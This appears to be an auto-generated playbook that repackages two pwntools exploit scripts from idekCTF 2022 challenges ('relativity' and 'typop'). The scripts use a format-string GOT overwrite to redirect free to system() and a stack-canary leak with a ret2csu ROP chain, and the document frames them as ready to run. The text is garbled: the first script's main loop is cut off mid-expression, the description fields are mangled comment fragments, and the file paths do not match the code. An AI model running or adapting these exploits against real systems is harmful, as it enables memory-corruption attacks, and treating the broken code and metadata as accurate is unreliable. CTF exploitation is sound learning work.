# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-05B2CDA18D7C7BC8`
> Repository: nobodyisnobody/write-ups
> Original path: idekCTF.2022/pwn/relativity/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/idekCTF.2022/pwn/relativity/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** IdekCTF.2022
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 loop that wait for good aslr, and do ret2main

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 loop that wait for good aslr, and do ret2main

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2 loop that wait for good aslr, and do ret2main

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'error'

exe = ELF("vuln_patched")
libc = ELF("./libc-2.31.so")
ld = ELF("./ld-2.31.so")

# shortcuts
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "relativity.chal.idek.team", "1337"

# loop that wait for good aslr, and do ret2main
count = 0
while (count>24) > 16) or ((stack & 0xff) != 0x60):
    p.close()
    continue
  print('stack = '+hex(stack))
  print('prog = '+hex(exe.address))
  print('libc base = '+hex(libc.address))
  p.recvuntil('PIPO', drop=True)
  buff=p.recv(timeout=1)
  if 'void' in buff:
    print(buff)
    break
  else:
    p.close()
    continue

low = (exe.address+0x127f)&0xffff
# set stack pointers to points to good place on stack
p.sendline('%c'*15+'%9c'+'%hhn'+'%c'*26+'%'+str(low-(0x18+26))+'c%hn')

sla('void? \n', '%c'*6+'%138c'+'%hhn'+'%c'*35+'%'+str(low-(0x90+35))+'c%hn')

# 1. set GOT entry of system to system() and restart vuln
print('1')
low2 = (exe.address+0x4018)&0xffff
low3 = (libc.sym['system'])&0xffff
sla('void? \n', '%c'*10+'%'+str(low2-10)+'c'+'%hn'+'%c'*31+'%'+str( ((0x10000-low2)-31) + low )+'c%hn')
sla('void? \n', '%c'*18+'%'+str(low3-18)+'c'+'%hn'+'%c'*23+'%'+str( ((0x10000-low3)-23) + low )+'c%hn')
# 2. set GOT entry of system to system() and restart vuln
print('2')
low2 = (exe.address+0x401a)&0xffff
low3 = (libc.sym['system']>>16)&0xffff
sla('void? \n', '%c'*10+'%'+str(low2-10)+'c'+'%hn'+'%c'*31+'%'+str( ((0x10000-low2)-31) + low )+'c%hn')
sla('void? \n', '%c'*18+'%'+str(low3-18)+'c'+'%hn'+'%c'*23+'%'+str( ((0x10000-low3)-23) + low )+'c%hn')
# 3. set GOT entry of system to system() and restart vuln
print('3')
low2 = (exe.address+0x401c)&0xffff
low3 = (libc.sym['system']>>32)&0xffff
sla('void? \n', '%c'*10+'%'+str(low2-10)+'c'+'%hn'+'%c'*31+'%'+str( ((0x10000-low2)-31) + low )+'c%hn')
sla('void? \n', '%c'*18+'%'+str(low3-18)+'c'+'%hn'+'%c'*23+'%'+str( ((0x10000-low3)-23) + low )+'c%hnPIPO')

p.recvuntil('PIPO', drop=True)
# now we can send commands, they will be executed when vuln() function try to free our buffer (as free has beend replaced by system)
p.sendline('id;cat flag*;')

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'debug'

exe = ELF("chall_patched")
libc = ELF("./libc-2.31.so")
ld = ELF("./ld-2.31.so")

# shortcuts
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

rop = ROP(exe)

host, port = "typop.chal.idek.team", "1337"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path])

sla('survey?\n', 'y')
sa('ctf?\n', 'A'*11)

p.recvuntil('A'*11, drop=True)
canary = u64(b'\x00'+p.recv(7))
print('canary = '+hex(canary))

stack = u64(p.recvuntil('\n',drop=True).ljust(8,b'\x00'))
print('stack = '+hex(stack))

payload = 'A'*10+p64(canary)
sa('feedback?\n', payload)

sla('survey?\n', 'y')
sa('ctf?\n', 'A'*26)

p.recvuntil('A'*26, drop=True)
exe.address = u64(p.recvuntil('\n',drop=True).ljust(8,b'\x00')) - 0x1447
print('prog = '+hex(exe.address))

csu1 = exe.address+0x14ca
csu2 = exe.address+0x14b0

payload = 'A'*2+p64(exe.address+0x1249)+p64(canary)+p64(stack)+p64(csu1)+p64(0)+p64(1)+p64(0x66)+p64(0x6c)+p64(0x61)+p64(stack-0x20)+p64(csu2)
sa('feedback?\n', payload)

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `idekCTF.2022/pwn/relativity/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/idekCTF.2022/pwn/relativity/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/idekCTF.2022/pwn/typop/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
